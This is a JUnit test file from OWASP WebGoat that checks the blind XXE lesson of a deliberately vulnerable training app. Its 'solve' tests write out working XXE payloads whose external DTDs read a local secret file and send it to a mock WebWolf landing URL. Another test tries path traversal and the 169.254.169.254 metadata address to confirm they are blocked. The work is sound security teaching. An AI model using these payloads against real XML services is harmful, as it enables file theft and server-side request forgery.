/*
 * SPDX-FileCopyrightText: Copyright © 2017 WebGoat authors
 * SPDX-License-Identifier: GPL-2.0-or-later
 */
package org.owasp.webgoat.lessons.xxe;

import static com.github.tomakehurst.wiremock.client.WireMock.aResponse;
import static com.github.tomakehurst.wiremock.client.WireMock.getRequestedFor;
import static com.github.tomakehurst.wiremock.client.WireMock.urlMatching;
import static com.github.tomakehurst.wiremock.core.WireMockConfiguration.options;
import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.jsonPath;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.github.tomakehurst.wiremock.WireMockServer;
import com.github.tomakehurst.wiremock.client.WireMock;
import com.github.tomakehurst.wiremock.verification.LoggedRequest;
import java.io.File;
import java.util.List;
import org.hamcrest.CoreMatchers;
import org.hamcrest.Matchers;
import org.junit.jupiter.api.AfterAll;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.owasp.webgoat.WithWebGoatUser;
import org.owasp.webgoat.container.plugins.LessonTest;
import org.springframework.http.MediaType;
import org.springframework.test.context.DynamicPropertyRegistry;
import org.springframework.test.context.DynamicPropertySource;
import org.springframework.test.web.servlet.request.MockMvcRequestBuilders;
import org.springframework.test.web.servlet.setup.MockMvcBuilders;

@WithWebGoatUser
class BlindSendFileAssignmentTest extends LessonTest {

  private static final WireMockServer webwolfServer =
      new WireMockServer(options().dynamicPort());

  static {
    webwolfServer.start();
  }

  private final int port = webwolfServer.port();

  @DynamicPropertySource
  static void webWolf(DynamicPropertyRegistry registry) {
    registry.add("webwolf.url", () -> "http://localhost:" + webwolfServer.port() + "/WebWolf");
  }

  @AfterAll
  static void stopWebWolf() {
    webwolfServer.stop();
  }

  @BeforeEach
  void setup() {
    webwolfServer.resetAll();
    this.mockMvc = MockMvcBuilders.webAppContextSetup(this.wac).build();
  }

  private int countComments() throws Exception {
    var response =
        mockMvc
            .perform(get("/xxe/comments").contentType(MediaType.APPLICATION_JSON))
            .andExpect(status().isOk())
            .andReturn();
    return new ObjectMapper().reader().readTree(response.getResponse().getContentAsString()).size();
  }

  private void containsComment(String expected) throws Exception {
    mockMvc
        .perform(get("/xxe/comments").contentType(MediaType.APPLICATION_JSON))
        .andExpect(status().isOk())
        .andExpect(jsonPath("$.[*].text").value(Matchers.hasItem(expected)));
  }

  @Test
  void validCommentMustBeAdded() throws Exception {
    int nrOfComments = countComments();
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/xxe/blind")
                .content("<comment><text>test</text></comment>"))
        .andExpect(status().isOk())
        .andExpect(
            jsonPath("$.feedback", CoreMatchers.is(messages.getMessage("assignment.not.solved"))));
    assertThat(countComments()).isEqualTo(nrOfComments + 1);
  }

  @Test
  void wrongXmlShouldGiveErrorBack() throws Exception {
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/xxe/blind")
                .content("<comment><text>test</ext></comment>"))
        .andExpect(status().isOk())
        .andExpect(
            jsonPath("$.feedback", CoreMatchers.is(messages.getMessage("assignment.not.solved"))))
        .andExpect(
            jsonPath("$.output", CoreMatchers.is(messages.getMessage("xxe.parse.error"))));
  }

  @Test
  @WithWebGoatUser
  void simpleXXEShouldNotWork() throws Exception {
    File targetFile = new File(webGoatHomeDirectory, "/XXE/" + "test" + "/secret.txt");
    String content =
        "<?xml version=\"1.0\" standalone=\"yes\" ?><!DOCTYPE user [<!ENTITY root SYSTEM"
            + " \"file:///%s\"> ]><comment><text>&root;</text></comment>";
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/xxe/blind")
                .content(String.format(content, targetFile.toString())))
        .andExpect(status().isOk());
    containsComment("Nice try, you need to send the file to WebWolf");
  }

  @Test
  void solve() throws Exception {
    File targetFile = new File(webGoatHomeDirectory, "/XXE/test/secret.txt");
    // Host DTD on WebWolf site
    String dtd =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            + "<!ENTITY % file SYSTEM \""
            + targetFile.toURI().toString()
            + "\">\n"
            + "<!ENTITY % all \"<!ENTITY send SYSTEM 'http://localhost:"
            + port
            + "/WebWolf/landing?text=%file;'>\">\n"
            + "%all;";
    webwolfServer.stubFor(
        WireMock.get(WireMock.urlMatching("/WebWolf/files/test/test.dtd"))
            .willReturn(aResponse().withStatus(200).withBody(dtd)));
    webwolfServer.stubFor(
        WireMock.get(urlMatching("/WebWolf/landing.*")).willReturn(aResponse().withStatus(200)));

    // Make the request from WebGoat
    String xml =
        "<?xml version=\"1.0\"?>"
            + "<!DOCTYPE comment ["
            + "<!ENTITY % remote SYSTEM \"http://localhost:"
            + port
            + "/WebWolf/files/test/test.dtd\">"
            + "%remote;"
            + "]>"
            + "<comment><text>test&send;</text></comment>";
    performXXE(xml);
  }

  @Test
  void solveOnlyParamReferenceEntityInExternalDTD() throws Exception {
    File targetFile = new File(webGoatHomeDirectory, "/XXE/test/secret.txt");
    // Host DTD on WebWolf site
    String dtd =
        "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            + "<!ENTITY % all \"<!ENTITY send SYSTEM 'http://localhost:"
            + port
            + "/WebWolf/landing?text=%file;'>\">\n";
    webwolfServer.stubFor(
        WireMock.get(WireMock.urlMatching("/WebWolf/files/test/test.dtd"))
            .willReturn(aResponse().withStatus(200).withBody(dtd)));
    webwolfServer.stubFor(
        WireMock.get(urlMatching("/WebWolf/landing.*")).willReturn(aResponse().withStatus(200)));

    // Make the request from WebGoat
    String xml =
        "<?xml version=\"1.0\"?>"
            + "<!DOCTYPE comment ["
            + "<!ENTITY % file SYSTEM \""
            + targetFile.toURI()
            + "\">\n"
            + "<!ENTITY % remote SYSTEM \"http://localhost:"
            + port
            + "/WebWolf/files/test/test.dtd\">"
            + "%remote;"
            + "%all;"
            + "]>"
            + "<comment><text>test&send;</text></comment>";
    performXXE(xml);
  }

  @Test
  void dtdOutsideTheWebWolfFilesOfTheUserIsNotFetched() throws Exception {
    webwolfServer.stubFor(
        WireMock.get(urlMatching(".*")).willReturn(aResponse().withStatus(200).withBody("")));
    for (var target :
        List.of(
            "http://localhost:" + port + "/WebWolf/files/other/test.dtd",
            "http://localhost:" + port + "/WebWolf/files/test/../other/test.dtd",
            "http://localhost:" + port + "/internal",
            "http://169.254.169.254/latest/meta-data/")) {
      mockMvc
          .perform(
              MockMvcRequestBuilders.post("/xxe/blind")
                  .content(
                      "<?xml version=\"1.0\"?><!DOCTYPE comment [<!ENTITY % remote SYSTEM \""
                          + target
                          + "\">%remote;]><comment><text>test</text></comment>"))
          .andExpect(status().isOk())
          .andExpect(
              jsonPath("$.output", CoreMatchers.is(messages.getMessage("xxe.entity.blocked"))));
    }
    assertThat(webwolfServer.getAllServeEvents()).isEmpty();
  }

  private void performXXE(String xml) throws Exception {
    // Call with XXE injection
    mockMvc
        .perform(MockMvcRequestBuilders.post("/xxe/blind").content(xml))
        .andExpect(status().isOk())
        .andExpect(
            jsonPath("$.feedback", CoreMatchers.is(messages.getMessage("assignment.not.solved"))));

    List<LoggedRequest> requests =
        webwolfServer.findAll(getRequestedFor(urlMatching("/WebWolf/landing.*")));
    assertThat(requests.size()).isEqualTo(1);
    String text = requests.get(0).getQueryParams().get("text").firstValue();

    // Call with retrieved text
    mockMvc
        .perform(
            MockMvcRequestBuilders.post("/xxe/blind")
                .content("<comment><text>" + text + "</text></comment>"))
        .andExpect(status().isOk())
        .andExpect(
            jsonPath("$.feedback", CoreMatchers.is(messages.getMessage("assignment.solved"))));
  }
}
